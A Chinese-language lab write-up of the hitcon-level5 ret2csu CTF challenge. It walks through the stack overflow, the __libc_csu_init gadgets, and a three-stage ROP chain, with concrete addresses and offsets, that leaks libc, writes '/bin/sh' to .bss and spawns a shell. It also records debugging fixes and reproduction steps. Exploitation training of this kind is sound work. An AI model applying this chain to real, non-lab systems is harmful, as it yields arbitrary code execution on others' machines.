# ret2csu 阶段 6 分析（中级扩展）

本文记录实验 2A 中级扩展 ret2csu 的独立分析、方案比较和本地复现。
题目采用 CTF Wiki 中级 ROP 页面使用的 `hitcon-level5`。

**结论**：`vulnerable_function` 用 `read(0, buf, 512)` 写入 `char buf[128]`，
可覆盖返回地址。利用 `__libc_csu_init` 的 `pop` 与 `call` 两个 gadget，
分三阶段完成：

1. `write(1, write_got, 8)` 泄漏 libc 中 `write` 的运行时地址；
2. `read(0, bss, 16)` 把 `execve`（或 `system`）地址和 `"/bin/sh"` 写入 `.bss`；
3. 调用 `[bss]`，以 `rdi=bss+8` 执行 `execve("/bin/sh", 0, 0)` 或
   `system("/bin/sh")`。

实际验证：`execve` 方案连续 5 次通过；`system` 方案在修正 x86-64 栈对齐后
也连续 5 次通过。

## 1. 题目获取与校验

| 项目 | 内容 |
| --- | --- |
| 题目 | CTF Wiki 中级 ROP 示例 `hitcon-level5`（ret2csu） |
| 来源仓库 | <https://github.com/ctf-wiki/ctf-challenges> |
| 来源提交 | `18d67d158d0729fca20597723c763f475f7968cd`（master，2025-05-01） |
| 源文件路径 | `pwn/linux/user-mode/stackoverflow/ret2__libc_csu_init/hitcon-level5/` |
| 下载日期（UTC） | 2026-11-30 |

| 文件 | 大小 | SHA-256 | GitHub blob SHA-1 |
| --- | --- | --- | --- |
| `level5` | 8696 | `16c4c3a872b2cf50dfead622fee7f2087fe5472882a8179dc67eda7b7c2e7ab6` | `fca0044da88659f890b710c5b9aca280414e010f` |
| `libc.so` / `libc.so.6` | 1868984 | `4cd1a422a9aafcdcb1931ac8c47336384554727f57a02c59806053a4693f1c71` | `0101d5c89d19ff59d4b3ad1c3571884cb6671273` |

本地文件位于 `cases/ret2csu/target/`。上游未声明再分发许可，二进制和
附带的 libc 都不提交到仓库，`target/` 已在 `.gitignore` 中忽略。

获取与校验：

```bash
mkdir -p cases/ret2csu/target
for f in level5 libc.so libc.so.6; do
  curl -L -o "cases/ret2csu/target/$f" \
    "https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2__libc_csu_init/hitcon-level5/$f"
done
chmod +x cases/ret2csu/target/level5
sha256sum cases/ret2csu/target/level5 cases/ret2csu/target/libc.so cases/ret2csu/target/libc.so.6
```

## 2. 文件、架构与实际 libc

```text
ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32,
BuildID[sha1]=45a4cee8f6bcc184507b3bea0f0c2e2d603650bd, not stripped
```

| 项目 | 附带 `libc.so` | 本机实际加载 |
| --- | --- | --- |
| 路径 | `cases/ret2csu/target/libc.so` | `/usr/lib/x86_64-linux-gnu/libc.so.6` |
| 版本 | Ubuntu GLIBC **2.23**-0ubuntu9 | Ubuntu GLIBC **2.35**-0ubuntu3.18 |
| `write` 偏移 | `0xf7280` | `0x114940` |
| `execve` 偏移 | `0xcc770` | `0xeafc0` |
| `system` 偏移 | `0x45390` | `0x50d00` |
| 动态加载器 | — | `/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2` |

运行 `./level5` 时实际加载的是系统 glibc 2.35，不是同目录下的 2.23。
`solve.py` 通过 `process.libs()` 读取实际 libc 路径和 base，并把
`leaked_write - offset_write` 与进程实际 base 精确比较；不一致直接报错。
`--libc` 指定文件时还会比对它与实际加载文件的 SHA-256，两者都一致才
继续。

## 3. 保护机制

`checksec`（pwntools 4.15.1）实际输出：

```text
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No
```

（pwntools 4.15.1 只在存在调试信息时输出 `Debuginfo: Yes`；本题没有
这一行。`file` 显示 not stripped，但无 DWARF 调试信息。）

| 保护 | 实际状态 | 对本题的影响 |
| --- | --- | --- |
| RELRO | Partial | GOT 可读，`write@got` 可用来泄漏。 |
| Stack Canary | 未启用 | 覆盖返回地址没有保护值检查。 |
| NX | 已启用 | 不执行栈/数据；本题只用已有代码和 csu gadget。 |
| PIE | 未启用 | `main`、csu gadget、GOT、`.bss` 地址固定。 |
| ASLR | 系统开启 | libc base 每次变化，必须先泄漏 `write`。 |

## 4. 漏洞、偏移与返回路径

关键源码（上游 `level5.c`）：

```c
void vulnerable_function() {
    char buf[128];
    read(STDIN_FILENO, buf, 512);
}

int main(int argc, char** argv) {
    write(STDOUT_FILENO, "Hello, World\n", 13);
    vulnerable_function();
}
```

`vulnerable_function` 的反汇编：

```asm
0000000000400566 <vulnerable_function>:
  400566: 55                    push   rbp
  400567: 48 89 e5              mov    rbp,rsp
  40056a: 48 83 c4 80           add    rsp,0xffffffffffffff80
  40056e: 48 8d 45 80           lea    rax,[rbp-0x80]
  400572: ba 00 02 00 00        mov    edx,0x200
  400577: 48 89 c6              mov    rsi,rax
  40057a: bf 00 00 00 00        mov    edi,0x0
  40057f: e8 bc fe ff ff        call   400440 <read@plt>
  400584: 90                    nop
  400585: c9                    leave
  400586: c3                    ret
```

`buf` 在 `rbp-0x80`，保存的 `rbp` 占 8 字节，返回地址在 `rbp+8`：

```text
buf -> 返回地址 = 0x80 + 8 = 0x88 (136)
```

GDB 实测：

```text
buf(rbp-0x80) = 0x7fffffffe0d0
rbp           = 0x7fffffffe150
buf-to-ret    = 0x88 (136)
return address at 0x7fffffffe158
```

`main` 在调用 `vulnerable_function` 前会 `write(1, "Hello, World\n", 13)`；
每阶段返回 `main` 时会再次输出这一行，脚本用它作为阶段同步点。

## 5. `__libc_csu_init` gadget

`__libc_csu_init` 位于 `0x4005c0`，其中两个片段可用于 ROP：

```asm
400600: 4c 89 ea              mov    rdx,r13
400603: 4c 89 f6              mov    rsi,r14
400606: 44 89 ff              mov    edi,r15d
400609: 41 ff 14 dc           call   QWORD PTR [r12+rbx*8]
40060d: 48 83 c3 01           add    rbx,0x1
400611: 48 39 eb              cmp    rbx,rbp
400614: 75 ea                 jne    400600
400616: 48 83 c4 08           add    rsp,0x8
40061a: 5b                    pop    rbx
40061b: 5d                    pop    rbp
40061c: 41 5c                 pop    r12
40061e: 41 5d                 pop    r13
400620: 41 5e                 pop    r14
400622: 41 5f                 pop    r15
400624: c3                    ret
```

- `0x40061a`：`pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret`
- `0x400600`：`mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]`

因此：

| 寄存器 | 作用 |
| --- | --- |
| `r12` | **函数指针所在地址**（GOT 项或 `.bss` 中保存的指针） |
| `r13` | `rdx` |
| `r14` | `rsi` |
| `r15d` | `edi`（`mov edi,r15d` 会零扩展到 `rdi`） |
| `rbx` | 索引，设为 0 |
| `rbp` | 循环上界，设为 1，使 `call` 只执行一次 |

`call` 返回后，`add rsp,8` 跳过 1 个 qword，再 `pop` 6 个寄存器，最后
`ret`。因此 `csu_front` 之后需要 8 个 qword：1 个跳过 + 6 个 pop 占位 +
1 个最终返回地址；脚本用 `0x38`（7 个 qword）加 `last` 实现。

`0x400624` 是同一函数末尾的纯 `ret`，用于下面 `system` 方案的栈对齐。

## 6. 三阶段链与方案比较

`main` 已调用过 `write`，`vulnerable_function` 已调用过 `read`，因此这两个
GOT 项在 ROP 时都已解析；`[write_got]`/`[read_got]` 直接就是 libc 中的
运行时地址。

### 6.1 阶段 1：泄漏 write

```text
'A' * 0x88
+ p64(0x40061a) + rbx=0, rbp=1, r12=write_got, r13=8, r14=write_got, r15=1
+ p64(0x400600)
+ 'B' * 0x38
+ p64(main)
```

`csu_front` 设置 `rdx=8`、`rsi=write_got`、`edi=1`，并调用
`[write_got]`，即 `write(1, write_got, 8)`，泄漏 libc 中 `write` 的地址。
调用结束回到 `main`，再次输出 `Hello, World\n` 并进入下一轮输入。

计算：

```text
libc_base = leaked_write - offset_write
execve    = libc_base + offset_execve
system    = libc_base + offset_system
```

脚本用 `process.libs()` 的实际 libc base 精确校验 `libc_base`。

### 6.2 阶段 2：写入参数

```text
'A' * 0x88
+ csu_end + rbx=0, rbp=1, r12=read_got, r13=16, r14=bss, r15=0
+ csu_front
+ 'B' * 0x38
+ p64(main)
```

即 `read(0, bss, 16)`。随后发送 16 字节：

```text
p64(execve_addr 或 system_addr) + "/bin/sh\x00"
```

`.bss` 中 `[bss]` 是函数指针，`bss+8` 是字符串。

**时序注意**：第一次 `read` 的计数是 512。如果在发送阶段 2 的 ROP 链后
立即发送这 16 字节，第一次 `read` 可能把它们一起读进 `buf`，阶段 2 的
`read(0,bss,16)` 就收不到数据。脚本在发送 ROP 链后等待 `--delay`
（默认 0.5 秒），让第一次 `read` 先返回，再发送 16 字节。

### 6.3 阶段 3：最终调用

```text
'A' * 0x88
+ csu_end + rbx=0, rbp=1, r12=bss, r13=0, r14=0, r15=bss+8
+ csu_front
+ 'B' * 0x38
+ p64(main)
```

`csu_front` 设置 `rdx=0`、`rsi=0`、`edi=bss+8`，调用 `[bss]`：

- `--method execve`（默认）：`execve("/bin/sh", NULL, NULL)`；
- `--method system`：`system("/bin/sh")`。

### 6.4 方案比较

| 项目 | execve | system |
| --- | --- | --- |
| 需要的参数 | rdi=字符串，rsi=argv=0，rdx=envp=0 | rdi=字符串即可 |
| 是否需要栈对齐修正 | 不需要（系统调用不依赖 16 字节对齐） | **需要**额外 `ret` 修正 |
| 额外 shell 层 | 无，直接 execve | `system` 内部 `fork` 并执行 `/bin/sh -c` |
| 本题结果 | 5/5 通过 | 修正后 5/5 通过 |

`system` 方案最初在阶段 3 触发 SIGSEGV。原因：`csu_front` 中
`call [r12]` 时，函数入口的 RSP 与 x86-64 ABI 要求的 16 字节对齐相差 8；
`write`/`read`/`execve` 没有因此崩溃，而 `system` 内部的 `do_system`
使用 `movaps` 等对齐敏感指令，直接崩溃。在 `csu_end` 与 `csu_front` 之间插入一个纯
`ret`（`0x400624`）后，RSP 再前进 8 字节，函数入口恢复正确对齐，
`system` 方案 5/5 通过。

### 6.5 与其它思路的比较

- **ret2csu**：用程序自带的 csu gadget 设置 `rdi/rsi/rdx`，不需要先知道
  libc 地址；但需要目标二进制保留 `__libc_csu_init` 的这段结构。现代
  编译器/链接器可能不再生成它，必须先检查实际二进制。
- **return-to-libc gadget**：需要先泄漏 libc 基址，再从 libc 中找
  `pop rdi; ret` 等 gadget；本题第一阶段还没有 libc 地址，单靠它无法
  完成第一次泄漏，通常要和 csu 或其它固定 gadget 配合。
- **ret2dlresolve**：不依赖 libc 泄漏，但构造更复杂；本题 csu 已足够。

## 7. GDB 验证

在 `read` 返回后检查偏移，并在 `call [r12+rbx*8]`（`0x400609`）处
条件断点（只停在 `r12=write_got=0x601018` 的那次调用）：

```text
buf-to-ret = 0x88 (136)

at call [r12+rbx*8]: rbx=0x0 rbp=0x1
r12=0x601018 r13=0x8 r14=0x601018 r15=0x1
rdi=0x1 rsi=0x601018 rdx=0x8
call target value = 0x7ffff7d14940
```

`call target value` 是 libc 中 `write` 的运行时地址（GDB 默认关闭 ASLR）；
它对应的 libc base 为 `0x7ffff7c00000`，差值 `0x114940`，与本机实际
libc 的 `write` 偏移一致。对应脚本：`debug/check_stack.gdb`、
`debug/check_csu.gdb`。

## 8. 实际结果

`--method execve` 连续 5 次通过；`--method system` 修正对齐后连续 5 次
通过。一次 execve 运行的日志：

```text
[*] write@got=0x601018, read@got=0x601020, bss=0x601040, main=0x400587
[*] 实际 libc：/usr/lib/x86_64-linux-gnu/libc.so.6
[*] 进程映射中的 libc base：0x7caee7600000
[*] 最终调用：execve
[*] 偏移：write=0x114940, execve=0xeafc0
[*] 泄漏 write = 0x7caee7714940
[*] libc base = 0x7caee7600000, execve = 0x7caee76eafc0
[+] 验证通过：execve('/bin/sh') 执行了 echo STAGE6_RET2CSU_OK_42
```

ASLR 使每次 libc base 不同；脚本先泄漏再计算。远端干净克隆后，
execve 与 system 两种方案各 3/3 通过。

## 9. 失败与修正记录

1. **阶段同步少了换行**：最初用 `wait_for(b"Hello, World")`，它没有
   消费行尾的 `\n`；下一阶段读 8 字节泄漏时，第一个字节是残留的
   `0x0a`，得到 `0x...49400a` 这类错误地址，libc base 校验失败。
   修正：所有阶段等待 `b"Hello, World\n"`，再读取泄漏；之后 5/5 通过。
2. **system 方案栈对齐**：`system` 变体最初 5/5 SIGSEGV。GDB/ABI 分析确认
   `csu_front` 的 `call` 目标入口 RSP 对齐差 8；在 `csu_end` 与
   `csu_front` 之间插入纯 `ret`（`0x400624`）后恢复对齐，system 方案
   5/5 通过。execve 不需要这个修正。
3. **附带 libc 与实际 libc 不一致**：附带 2.23（`write=0xf7280`），
   实际 2.35（`write=0x114940`）。脚本默认读取实际 libc；指定 `--libc`
   时先比对文件 SHA-256，再比较 base；`--libc target/libc.so` 会因
   SHA-256（以及 base）不一致而报错退出。
4. **GDB 条件断点**：`0x400609` 在程序启动时会被 `__libc_csu_init`
   的初始化循环命中；直接用普通断点会停在错误的调用上。改为
   `break *0x400609 if $r12 == 0x601018`，只停在阶段 1 的 write 调用。

## 10. 限制与结论失效条件

- csu gadget 依赖该二进制保留 `__libc_csu_init` 的 `pop`/`call` 结构；
  重新编译或换工具链可能不存在，必须以实际反汇编为准。
- 固定地址依赖 No PIE；开启 PIE 后失效。Partial/Full RELRO 下 GOT
  都可读，本链只读取 `write@got`，不依赖 RELRO 级别；Full RELRO 可能
  影响其它需要写 GOT 的利用方式。
- 需要与实际运行进程匹配的 libc 文件；附带 2.23 不能直接用于本机 2.35。
- `r15d` 写入 `edi` 会零扩展，因此 `bss+8` 等参数地址必须落在 32 位
  可表示范围内（本题 `0x601048` 满足）。
- `system` 方案依赖栈对齐修正；`execve` 方案不依赖，但需要 `rsi/rdx`
  为 NULL 的 `argv/envp`。
- 获得的是题目进程的本地 shell，权限与启动题目进程的用户相同。

## 11. 干净环境的复现步骤

```bash
git clone https://github.com/zhangxiaopenpen/rop-2a-2026.git
cd rop-2a-2026

python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt

mkdir -p cases/ret2csu/target
for f in level5 libc.so libc.so.6; do
  curl -L -o "cases/ret2csu/target/$f" \
    "https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2__libc_csu_init/hitcon-level5/$f"
done
chmod +x cases/ret2csu/target/level5
sha256sum cases/ret2csu/target/level5 cases/ret2csu/target/libc.so cases/ret2csu/target/libc.so.6

python cases/ret2csu/solve.py --check                  # execve
python cases/ret2csu/solve.py --check --method system  # system
```

脚本会自动读取当前进程实际加载的 libc；系统 libc 不同时以打印的路径和
偏移为准。

## 12. 验收对照

| 阶段 6 验收项 | 对应内容 |
| --- | --- |
| 独立分析 | 第 4、5、6 节 |
| 方案比较 | 第 6.4、6.5 节（execve/system、csu 与其它思路） |
| 脚本 | `solve.py`，两种 `--method` |
| 实际结果 | 第 7、8 节 |
| 失败原因总结 | 第 9 节（换行同步、栈对齐、libc 匹配、GDB 断点） |
| Git 提交只包含阶段 6 相关文件 | 提交前检查暂存区 |

## 13. 提交记录

- 阶段 6 主体提交：`51a6884`（新增分析文档、复现脚本、校验和、GDB 脚本与来源记录）。
- 后续文档修正提交：见 `git log --oneline -- cases/ret2csu`。
- 远端分支：`origin/main`。

## 参考资料

- CTF Wiki 中级 ROP：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/>
- 题目仓库：<https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2__libc_csu_init/hitcon-level5>
- 题目源码与参考脚本：上述仓库的 `level5.c`、`level5.py`；参考脚本使用
  LibcSearcher，本实验改用本机实际 libc 并通过 `process.libs()` 校验。
- x86-64 System V ABI：函数入口的 16 字节栈对齐约定。
